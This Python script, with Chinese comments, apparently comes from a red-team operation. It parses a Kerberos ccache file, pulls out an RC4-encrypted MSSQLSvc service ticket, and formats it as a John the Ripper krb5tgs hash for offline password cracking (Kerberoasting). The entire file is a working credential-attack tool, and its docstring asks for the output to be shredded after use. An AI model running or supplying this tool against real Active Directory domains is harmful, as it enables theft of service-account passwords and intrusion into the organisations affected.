# -*- coding: utf-8 -*-
"""TGS ccache → john krb5tgs(etype 23) 哈希提取器（Wave A ops 通道 · M4 先例同型）。

用法: rt_extract.py <ccache> <account> <realm> <spn-with-tilde>
实现注记: Kali Debian 打包 impacket 0.13.1 无 impacket.ccache 模块 → 改纯 stdlib
Ticket DER 扫描（0x61 应用标签定位 + sname/etype/cipher 解析），零第三方依赖。
凭据纪律: 输出只写临时 hash 文件，本脚本不含任何凭据值；用后 shred。
"""
import base64
import binascii
import sys


def read_tlv(buf, pos):
    """返回 (tag, content_bytes, next_pos)；支持长长度型。越界抛 IndexError。"""
    tag = buf[pos]
    pos += 1
    ln = buf[pos]
    pos += 1
    if ln & 0x80:
        nbytes = ln & 0x7F
        if nbytes == 0 or nbytes > 4:
            raise ValueError("bad long-form length")
        ln = int.from_bytes(buf[pos:pos + nbytes], "big")
        pos += nbytes
    if pos + ln > len(buf):
        raise ValueError("length overruns buffer")
    return tag, buf[pos:pos + ln], pos + ln


def children(b):
    out = []
    pos = 0
    while pos < len(b):
        tag, content, pos = read_tlv(b, pos)
        out.append((tag, content))
    return out


def try_parse_ticket(raw):
    """解析 Ticket DER（MIT krb5 CONTEXT-SPECIFIC 形态）；成功返回 (realm, sname, etype, cipher)。

    Ticket ::= [APPL 1] SEQ { [0] vno INT, [1] realm GS, [2] PrincipalName, [3] EncryptedData }
    PrincipalName ::= SEQ { [0] name-type INT, [1] name-string SEQ{GS...} }
    EncryptedData ::= SEQ { [0] etype INT, [1] kvno OPTIONAL, [2] cipher OCTET STRING }
    """
    tag, content, _ = read_tlv(raw, 0)
    if tag != 0x61:
        return None
    tag, seq_b, _ = read_tlv(content, 0)
    if tag not in (0x30,):
        return None
    fields = children(seq_b)
    tags = [t for t, _ in fields]
    if len(fields) < 4 or tags[:4] != [0xA0, 0xA1, 0xA2, 0xA3]:
        return None
    vno_content = read_tlv(fields[0][1], 0)[1]
    if int.from_bytes(vno_content, "big") != 5:
        return None
    realm = read_tlv(fields[1][1], 0)[1].decode("utf-8", errors="replace")
    # PrincipalName：0xA2 内容 = SEQ TLV{ 0xA0 type, 0xA1 SEQ{GS...} } → 先解 SEQ
    inner = children(read_tlv(fields[2][1], 0)[1])
    names = []
    for t, c in inner:
        if t == 0xA1:
            # 0xA1 内容 = SEQ TLV{ GS... } → 再解一层 SEQ
            strings = children(read_tlv(c, 0)[1])
            for tt, cc in strings:
                if tt in (0x1B, 0x0C, 0x16, 0x1A):
                    names.append(cc.decode("utf-8", errors="replace"))
    sname = "/".join(names)
    # EncryptedData：0xA3 内容 = SEQ TLV{ 0xA0 etype, [0xA1 kvno], 0x?? cipher } → 先解 SEQ
    enc_fields = children(read_tlv(fields[3][1], 0)[1])
    etype = None
    cipher = None
    for t, c in enc_fields:
        if t == 0xA0:
            etype = int.from_bytes(read_tlv(c, 0)[1], "big")
        elif t == 0xA2:
            # [2] cipher：0xA2 包装 OCTET STRING
            inner_cipher = read_tlv(c, 0)
            if inner_cipher[0] == 0x04:
                cipher = inner_cipher[1]
    if etype is None or cipher is None:
        return None
    return realm, sname, etype, cipher


def main():
    ccache_path, account, realm_out, spn_tilde = sys.argv[1:5]
    buf = open(ccache_path, "rb").read()
    found = None
    for i, b in enumerate(buf):
        if b != 0x61:
            continue
        try:
            parsed = try_parse_ticket(buf[i:])
        except (IndexError, ValueError):
            continue
        if not parsed:
            continue
        realm, sname, etype, cipher = parsed
        if "MSSQLSvc" in sname:
            found = (realm, sname, etype, cipher)
            break
    if not found:
        print("EXTRACT_FAIL: MSSQLSvc ticket not found in ccache", file=sys.stderr)
        sys.exit(1)
    realm, sname, etype, cipher = found
    if etype != 23:
        print(f"EXTRACT_FAIL: etype={etype} (需 etype 23 arcfour)", file=sys.stderr)
        sys.exit(1)
    cksum = binascii.hexlify(cipher[:16]).decode()
    edata2 = base64.b64encode(cipher[16:]).decode()
    line = "$krb5tgs$23$*" + account + "$" + realm + "$" + spn_tilde + "*$" + cksum + "$" + edata2
    sys.stdout.write(line + "\n")


if __name__ == "__main__":
    main()
